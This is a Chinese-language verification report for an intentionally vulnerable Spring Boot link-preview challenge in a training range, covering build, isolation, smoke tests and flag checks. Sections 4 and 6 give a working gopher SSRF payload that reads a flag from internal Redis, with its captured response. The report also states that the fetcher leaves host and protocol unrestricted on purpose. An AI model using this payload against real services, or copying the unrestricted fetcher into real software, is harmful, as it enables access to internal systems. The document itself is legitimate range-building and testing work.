# ssrf-java-spring 验证报告

> 验证日期：2026-12-29（Asia/Shanghai）
> 验证对象：`challenges/ssrf-java-spring`（漏洞版，按《调度需求文档》与《CNS-A 靶场场景 3–6 共同交付规范》交付）
> 结论：**全部通过**。镜像通过 `docker compose up -d --build` 实际构建成功；`app` 与仅内网可达的 `redis` 两个容器均 `healthy`；正常预览功能可用；通过 `/api/preview` 传入 `gopher://redis:6379/_GET%20range%3Aflag%0D%0A` 实际读取到 Redis 中的 Flag，且 Flag 只从该 SSRF 响应中获得；`/verify`、自定义 FLAG 实例隔离、非 root、Java 进程环境移除 `FLAG` 均已实测。

## 1. 环境

| 项目 | 版本 / 值 |
|---|---|
| 宿主机 | Windows 11，工作目录 `C:\Users\吴江涛\Documents\Web安全靶场-题目A` |
| Docker | 29.10.2（Docker Desktop，Linux 容器，WSL2） |
| Docker Compose | v5.8.1 |
| 构建镜像 | `maven:3.9-eclipse-temurin-17`（Maven 3.9.16，Java 17.0.20.1） |
| 运行镜像基础 | `eclipse-temurin:17-jre-jammy`（Ubuntu 22.04.5） |
| 应用运行时 | Java 17.0.21.1（Temurin，容器内 `java -version` 实测）· Spring Boot 3.3.5 · 内嵌 Apache Tomcat 10.1.31 |
| 抓取器 | curl 7.81.0-1ubuntu1.33（实测 `Protocols` 含 `gopher`、`gophers`、`http`、`https` 等） |
| 应用内 Redis 工具 | redis-cli 6.0.16（`redis-tools` 包） |
| Redis 容器 | `redis:7.4-alpine`，Redis 7.4.12，启动参数 `--save "" --appendonly no --timeout 1` |
| 冒烟测试 | Python 3.14.7（仅标准库） |
| 主测试实例 | compose 项目 `cns-ssrf`，`HOST_PORT=18004`，容器 `cns-ssrf-app-1` / `cns-ssrf-redis-1` |
| 隔离实例 | compose 项目 `cns-ssrf-custom`，`HOST_PORT=18014`，使用自定义 FLAG（测试后已 `down`） |
| 截图 | [`01-link-preview.png`](01-link-preview.png)（Edge 无头浏览器实际渲染） |

## 2. 镜像构建

命令（在场景目录执行）：

```powershell
$env:HOST_PORT = '18004'
docker compose -p cns-ssrf build --progress plain
Remove-Item Env:HOST_PORT
```

实际结果：`build_exit=0`。关键日志摘录：

```text
#11 [stage-1 ...] Setting up curl (7.81.0-1ubuntu1.33) ...
#11 [stage-1 ...] Setting up redis-tools (5:6.0.16-1ubuntu1.2) ...
#11 [stage-1 ...] curl 7.81.0 (x86_64-pc-linux-gnu) ... Protocols: dict file ftp ftps gopher gophers http https ...
#11 [stage-1 ...] redis-cli 6.0.16
#11 DONE 56.0s

#12 [builder 4/6] RUN mvn -B -ntp -q dependency:go-offline
#12 DONE 98.7s

#16 [builder 6/6] RUN mvn -B -ntp -q -DskipTests package && cp target/ssrf-java-spring.jar /build/app.jar
#16 DONE 5.5s

#21 naming to docker.io/cns-range/ssrf-java-spring:latest done
```

- 最终镜像：`cns-range/ssrf-java-spring:latest`，实测大小 **465MB**，镜像 ID `f781d5702232`。
- 本机没有 Maven/JDK，构建完全在 Docker 多阶段内完成；`src/` 源码直接参与构建，没有预构建 JAR。
- 构建期需要容器访问 Maven Central 与 Ubuntu 软件源（本次从已有基础镜像开始，apt 阶段约 56 秒、依赖解析约 99 秒、打包约 5.5 秒）。运行期正常功能不依赖外部互联网。
- `docker compose -p cns-ssrf config` 配置校验通过。

## 3. 启动、资源与非 root 验证

启动命令：

```powershell
$env:HOST_PORT = '18004'
docker compose -p cns-ssrf up -d
Remove-Item Env:HOST_PORT
```

`docker compose -p cns-ssrf ps` 实际输出：

```text
NAME               IMAGE                               COMMAND                  SERVICE   STATUS                    PORTS
cns-ssrf-app-1     cns-range/ssrf-java-spring:latest   "/app/entrypoint.sh"     app       Up (healthy)              0.0.0.0:18004->8080/tcp
cns-ssrf-redis-1   redis:7.4-alpine                    "docker-entrypoint.s…"   redis     Up (healthy)              6379/tcp
```

应用日志关键行（Flag 值未出现在日志中）：

```text
app-1  | [entrypoint] bootstrapping instance flag into redis key range:flag (value hidden)
app-1  | [entrypoint] starting preview application on 0.0.0.0:8080
app-1  | ... Starting SsrfPreviewApplication v1.0.0 using Java 17.0.21.1 with PID 1 (/app/app.jar started by range in /app)
app-1  | ... Tomcat started on port 8080 (http) with context path '/'
app-1  | ... Started SsrfPreviewApplication in 3.611 seconds (process running for 4.33)
```

| 检查项 | 实际结果 |
|---|---|
| 健康检查 | `GET http://127.0.0.1:18004/healthz` → `HTTP 200 {"status":"UP"}` |
| app 运行用户 | `docker top cns-ssrf-app-1` → `10001 java -Xms32m -Xmx256m ... -jar /app/app.jar`；`docker exec ... id` → `uid=10001(range) gid=10001(range)`，PID 1 即 Java |
| Java 进程环境移除 `FLAG` | 解码 `/proc/1/environ` 得到 14 个键：`DEBIAN_FRONTEND, HOME, HOSTNAME, JAVA_HOME, JAVA_OPTS, JAVA_VERSION, LANG, LANGUAGE, LC_ALL, PATH, PWD, REDIS_HOST, REDIS_PORT, TZ`；`PID1_HAS_FLAG=False` |
| Docker 注入配置 | `docker inspect` 的 `Config.Env` 仍可见调度器注入的 `FLAG`（这是 Docker 传参所必需）；entrypoint 在 `exec java` 前 `unset FLAG`，Java PID 1 环境已不含它 |
| Redis 运行用户 | `docker top cns-ssrf-redis-1` → `999 redis-server *:6379`（官方镜像入口降权后的 redis 用户） |
| Redis 不发布宿主端口 | `docker port cns-ssrf-redis-1` 无输出；`docker compose ps` 仅显示 `6379/tcp`，无 `0.0.0.0:...` 映射；仅 `app` 发布 `${HOST_PORT}:8080` |
| Redis 中的 Flag 键 | 运维侧 `docker exec ... redis-cli TYPE range:flag` → `string`；`TTL range:flag` → `-1`；`GET range:flag` 返回当前实例 Flag（默认开发值），与 SSRF 读到的值一致 |
| Redis 空闲超时配置 | `CONFIG GET timeout` → `1` |
| 应用日志是否含 Flag | 对完整 app 日志按 `flag\{[^}]+\}` 匹配：`flag_like_tokens_in_app_logs=0`；entrypoint 日志只说明写入的键名，不打印值 |
| 内存/进程（冒烟测试后采样） | app：`136.2MiB / 768MiB`，`pids=25`，`cpu=0.14%`；redis：`12.25MiB / 96MiB`，`pids=6` |
| compose 资源限制 | app `mem_limit: 768m`、`cpus: 1.0`、`pids_limit: 256`；redis `mem_limit: 96m`、`cpus: 0.5`、`pids_limit: 64`；均 `security_opt: no-new-privileges:true`、`restart: "no"` |
| 重启恢复 | `docker compose -p cns-ssrf restart app` 后约 **7.3 秒** `/healthz` 恢复 `200 {"status":"UP"}`；entrypoint 重新把当前 `FLAG` 写入 Redis；重启后再次运行完整冒烟测试 **23/23 通过** |

`redis` 日志中的如下一行来自本次“以普通 HTTP 访问 Redis 读不到 Flag”的对照测试，属于 Redis 对跨协议请求的保护提示，不是应用缺陷：

```text
Possible SECURITY ATTACK detected. It looks like somebody is sending POST or Host: commands to Redis. ... Connection ... aborted.
```

## 4. curl gopher 前置实验（决定 payload 与 Redis 参数）

在正式接入应用前，用独立临时网络（`ssrf-probe-net`，测试后已清理）及临时 Redis 容器（`redis:7.4-alpine`，`redis-server --save '' --appendonly no --timeout 1`）验证 curl 7.81 的 gopher 行为：

| 负载 | curl 退出码 | 原始 stdout（base64 解码后） | 说明 |
|---|---|---|---|
| `gopher://ssrf-probe-redis:6379/_GET%20range:flag%0D%0A` | 0 | `$18\r\nflag{probe_abc123}\r\n` | Redis `--timeout 1` 在响应后关闭空闲连接，curl 正常退出 |
| `gopher://ssrf-probe-redis:6379/_GET%20range:flag%0D%0AQUIT%0D%0A` | 0 | `$18\r\nflag{probe_abc123}\r\n+OK\r\n` | 追加 `QUIT` 也能主动关闭连接（主机侧总耗时约 0.6 秒，含容器启动） |
| `gopher://ssrf-probe-redis:6379/_GET%20range%3Aflag%0D%0A` | 0 | `$18\r\nflag{probe_abc123}\r\n` | 对键中的 `:` 做百分号编码同样有效；正式负载采用此形式 |

结论：curl 的 gopher 选择器以 `_` 开头时会原样发送百分号解码后的字节，因此 `_GET%20range%3Aflag%0D%0A` 实际发送 `GET range:flag\r\n`；配合 Redis 空闲 1 秒关闭连接，**只发一条 GET、不追加 QUIT** 也能让 curl 以退出码 0 结束并返回完整响应。这也是 compose 中设置 `--timeout 1` 的原因。若后续把 Redis 改为 `timeout 0`，单 GET 负载会等到 curl `--max-time 8` 超时（退出码 28，应用按失败处理），需要改用追加 `QUIT` 的负载。

## 5. 正常功能验证（不依赖外部互联网）

| 步骤 | 请求 | 实际响应摘要 |
|---|---|---|
| 首页 | `GET /` | `200`，2420 字节；`<title>素材预览</title>`，包含「链接预览」「生成预览」与 `id="url-input"`；无题面、Hint、Flag 表单、`SSRF`/`gopher`/`redis` 等实现字样 |
| 静态资源 | `GET /app.js`、`GET /style.css` | 均 `200`；`node --check app.js` 通过；不含实现提示或 Flag |
| 演示文档 | `GET /demo/article.html` | `200`，`<title>春季新品素材包 · 使用说明</title>` |
| 正常预览演示文档 | `GET /api/preview?url=` + URL 编码的 `http://127.0.0.1:8080/demo/article.html` | `200 application/json`；`success=true`，`httpStatus=200`，`status="HTTP 200"`，`title="春季新品素材包 · 使用说明"`，`contentType="text/html"`，`content` 含「素材概览」；一次实测 `elapsedMs=52`（另一次为 8） |
| 正常预览首页 | 预览 `http://127.0.0.1:8080/` | `success=true`，`title="素材预览"`，`httpStatus=200`，正文含「粘贴一个链接」 |
| 正常预览健康检查 | 预览 `http://127.0.0.1:8080/healthz` | `success=true`，`title="127.0.0.1:8080"`，`status="HTTP 200"`，`content={"status":"UP"}`，不含 Flag |
| 空 URL | `GET /api/preview?url=` | `400 {"success":false,"status":"获取失败","title":"链接预览","content":"","error":"请输入要预览的链接"}` |
| 缺失 url 参数 | `GET /api/preview` | `400`，同上 |
| file 协议边界 | 预览 `file:///etc/passwd` | `200`，`success=false`，`error="无法获取该链接的内容：curl: (1) Protocol \"file\" not supported or disabled in libcurl"`，`content=""`，未读到本地文件 |
| 普通 HTTP 访问 Redis | 预览 `http://redis:6379/` | `200`，`success=false`，`error="无法获取该链接的内容：curl: (52) Empty reply from server"`，响应中无 Flag；Redis 记录跨协议请求告警 |
| 无法解析的主机（命令行补充验证，未在 smoke 中固化为断言） | 预览 `http://no-such-host.invalid/` | `200`，`success=false`，`status="获取失败"`，`httpStatus=0`，`content=""`，`elapsedMs=232`，`error="无法获取该链接的内容：curl: (6) Could not resolve host: no-such-host.invalid"` |

正常功能验证全部使用应用自身页面或 `/healthz`，没有依赖外部互联网。

## 6. 攻击链与通关接口（真实请求）

载荷（键 `range:flag`，URL 编码后为 `range%3Aflag`）：

```text
gopher://redis:6379/_GET%20range%3Aflag%0D%0A
```

该字符串作为 `url` 查询参数传给 `GET /api/preview`。一次实测响应（`elapsedMs` 随运行波动）：

```json
{
  "success": true,
  "url": "gopher://redis:6379/_GET%20range%3Aflag%0D%0A",
  "status": "已获取",
  "httpStatus": 0,
  "title": "redis:6379",
  "content": "$31\nflag{dev_ssrf_java_spring_2026}\n",
  "contentType": "",
  "effectiveUrl": "gopher://redis:6379/_GET%20range%3Aflag%0D%0A",
  "bytes": 38,
  "elapsedMs": 1460
}
```

- `$31` 是 Redis RESP 批量字符串声明的长度，正好等于 Flag `flag{dev_ssrf_java_spring_2026}` 的 31 字节；`content` 即 Redis 原始响应。
- 应用返回的是原始非 HTML 文本（不会做 HTML 提取），因此 Flag 出现在预览响应的 `content` 中；`title` 取自目标主机 `redis:6379`，`status` 为非 HTTP 响应的「已获取」。
- 冒烟脚本从 `content` 用 `flag\{[^}\r\n]+\}` 提取 Flag，再提交 `/verify`。

| 检查 | 实际结果 |
|---|---|
| `/verify` 正确值（SSRF 提取到的 Flag） | `200 {"passed":true}`，响应不含 Flag 本身 |
| `/verify` 错误值 | `200 {"passed":false}` |
| `/verify` 缺失 `flag` 字段 | `200 {"passed":false}` |
| `/verify` 空字符串 | `200 {"passed":false}` |
| `/verify` 非字符串（数字） | `200 {"passed":false}` |
| 通过预览请求 `GET http://127.0.0.1:8080/verify` | 上游 `405 Method Not Allowed`，预览内容无 Flag |
| 首页、`/healthz`、`/app.js`、`/style.css`、演示页、错误 `/verify` 响应 | 均不包含提取到的 Flag |
| 直接访问 Redis | 无宿主端口映射；仅 `app` 与 `redis` 在同一 compose 网络内可达 |

## 7. 自定义 FLAG 与双实例隔离

主实例 `cns-ssrf`（端口 18004，默认开发 Flag）运行期间，使用不同项目名和端口启动实例 B：

```powershell
$env:FLAG = 'flag{custom_ssrf_instance_b_7c1d}'
$env:HOST_PORT = '18014'
docker compose -p cns-ssrf-custom up -d --no-build
Remove-Item Env:FLAG, Env:HOST_PORT
```

| 检查 | 实际结果 |
|---|---|
| 实例 B 状态 | `cns-ssrf-custom-app-1` / `cns-ssrf-custom-redis-1` 均 `healthy`，端口 `18014->8080` |
| 实例 B 冒烟测试 | `--base-url http://127.0.0.1:18014 --expected-flag flag{custom_ssrf_instance_b_7c1d}` → **23/23 通过**；SSRF 从 Redis 读到自定义值 |
| 实例 A `/verify` 提交实例 B 的 Flag | `{"passed":false}` |
| 实例 B `/verify` 提交开发默认 Flag | `{"passed":false}` |
| 实例 B `/verify` 提交自己的 Flag | `{"passed":true}` |
| 清理 | `docker compose -p cns-ssrf-custom down` 成功，实例 A 保持运行；最终仅保留 `cns-ssrf` 两个容器 |

这验证了 Flag 每次实例启动由 `FLAG` 注入、经 entrypoint 写入 Redis，而不是写死在镜像或 compose 默认值中。

## 8. 自动化冒烟测试

命令：

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18004 --expected-flag "flag{dev_ssrf_java_spring_2026}"
```

最终实测（重启后、实例 B 清理后重新运行）：**23/23 通过，0 失败，退出码 0**。完整输出已保存为 [`smoke-test-output.txt`](smoke-test-output.txt)（UTF-8 无 BOM，2901 字节）。

脚本仅用 Python 标准库，覆盖：

1. `/healthz` 返回 200 且 `status=UP`；
2. 首页为浅色简洁「素材预览 / 链接预览」工具，具备 URL 输入与「生成预览」；
3. 首页不含题面、Hint、Flag 表单、`SSRF`/`gopher`/`redis`/`flag{` 等字样；
4. `app.js` / `style.css` 可访问且不含实现提示；
5. 演示文章页可访问；
6. 正常预览演示文章返回标题、正文、`HTTP 200` 状态与 `text/html` 类型；
7. 正常预览应用首页可用；
8. 正常预览 `/healthz` 可用且不含 Flag；
9. 空 `url` 与缺失 `url` 参数返回 400；
10. `file://` 被 fetcher 拒绝；
11. 普通 HTTP 访问 Redis 不返回 Flag；
12. gopher SSRF 负载返回 Redis RESP 批量响应并含 Flag；
13. 带 `--expected-flag` 时校验提取值与注入值一致；
14. gopher 预览标题为 `redis:6379`、状态为「已获取」；
15. `/verify` 拒绝错误、缺失、空值、非字符串 Flag；
16. `/verify` 接受 SSRF 提取到的 Flag 且不回显；
17. 经预览访问 `GET /verify`（上游 405）不泄露 Flag；
18. 首页、健康检查、静态资源、演示页、`/verify` 普通响应均不含提取到的 Flag；
19. 带 `--expected-flag` 时确认首页与健康检查不含期望 Flag。

> 不传 `--expected-flag` 时执行 21 项断言（跳过两处注入值一致性断言）；带参数时为 23 项。默认 base URL 为 `http://127.0.0.1:8080`（正常宿主端口），本次用 `--base-url` 指向测试端口 18004。

## 9. 已知局限与未验证项

- **截图**：首页已由 Edge 无头浏览器实际渲染并保存为 [`01-link-preview.png`](01-link-preview.png)；页面交互链路由真实 HTTP 请求验证。
- **`/verify` 在 Redis 不可用时的 503 分支**：实现为 Redis 读取失败时返回 `503 {"passed":false,"error":...}`，但本次未主动停止 Redis 触发该分支（避免影响主实例证据采集）。
- **Redis 持久化**：为保持 Flag 仅存在于内网 Redis 且镜像不可直接读取，Redis 配置 `--save "" --appendonly no`。`docker compose down` 后数据随容器删除，`up` 时由 entrypoint 重新注入当前 `FLAG`；若只单独重启 `redis` 容器（app 不重启），Flag 会丢失，此时 `/healthz` 显示 DOWN、`/verify` 返回 503，需要重启 app（或整个 compose 项目）让 entrypoint 重新写入。调度器正常以 `compose up/down` 管理实例时不受影响。
- **gopher 单 GET 依赖 Redis 空闲超时**：如第 4 节所述，若修改 compose 中 Redis 的 `--timeout 1`，需要相应调整攻击负载（追加 `QUIT`）或等待超时处理；当前场景保持该配置并已在文档注明。
- **构建期网络**：首次构建需要访问 Maven Central 与 Ubuntu 软件源；离线环境需预先缓存基础镜像及依赖/构建产物。正常功能测试不依赖外网。
- **只验证了自托管 URL**：正常功能用演示文档、首页与 `/healthz` 实测；未验证外部互联网页面/HTTPS 站点的抓取效果，但这不影响场景契约。
- **宿主 8080 冲突**：默认 `HOST_PORT=8080` 是交付契约；本机同时运行了 sqli 场景占用 8080，因此场景 4 的构建与测试按要求使用 `HOST_PORT=18004`、项目名 `cns-ssrf`。

## 10. 结论

| 交付要求 | 结果 |
|---|---|
| Java 17 / Spring Boot 3.3.5 / 内嵌 Tomcat，容器内 8080 | ✅ 源码与运行日志确认 |
| 两容器：`app` + 仅内网 `redis`，Redis 健康检查，app 依赖 healthy | ✅ compose 与实测状态确认；Redis 无宿主端口 |
| `FLAG` 仅注入 app，entrypoint 写入 Redis 并在 Java 进程中移除 | ✅ Redis `range:flag`；PID 1 环境无 `FLAG`；日志无 Flag |
| 浅色中文链接预览业务，正常预览返回标题/内容/状态，无题面/Hint/Flag 表单 | ✅ 正常预览与页面断言通过 |
| 后端不限制主机/端口/协议，curl 参数列表调用（非 shell） | ✅ `PreviewService` 使用 `ProcessBuilder(List)` + `--`；仅 `--proto` 排除 file |
| gopher 读取 Redis 并随预览返回 Flag | ✅ 实测 `content="$31\nflag{dev...}\n"`，提取后 `/verify` 通过 |
| `/healthz`、`/verify` 符合契约 | ✅ 200 UP；正确/错误/缺失/空/非字符串均符合 |
| 多阶段 Docker 构建，`docker compose up -d --build` 可用 | ✅ 实际构建成功，无 Maven 宿主机依赖 |
| 非 root、资源限制、healthcheck、不固定 container_name | ✅ uid 10001；768m/1.0/256；两个 healthcheck；支持 `-p` 并发 |
| 冒烟测试 ≥15 项、标准库、参数支持、真实输出存档 | ✅ 23 项，输出存档 2901 字节 |
| README 与验证报告真实、无虚构截图 | ✅ 已按实际结果记录 |
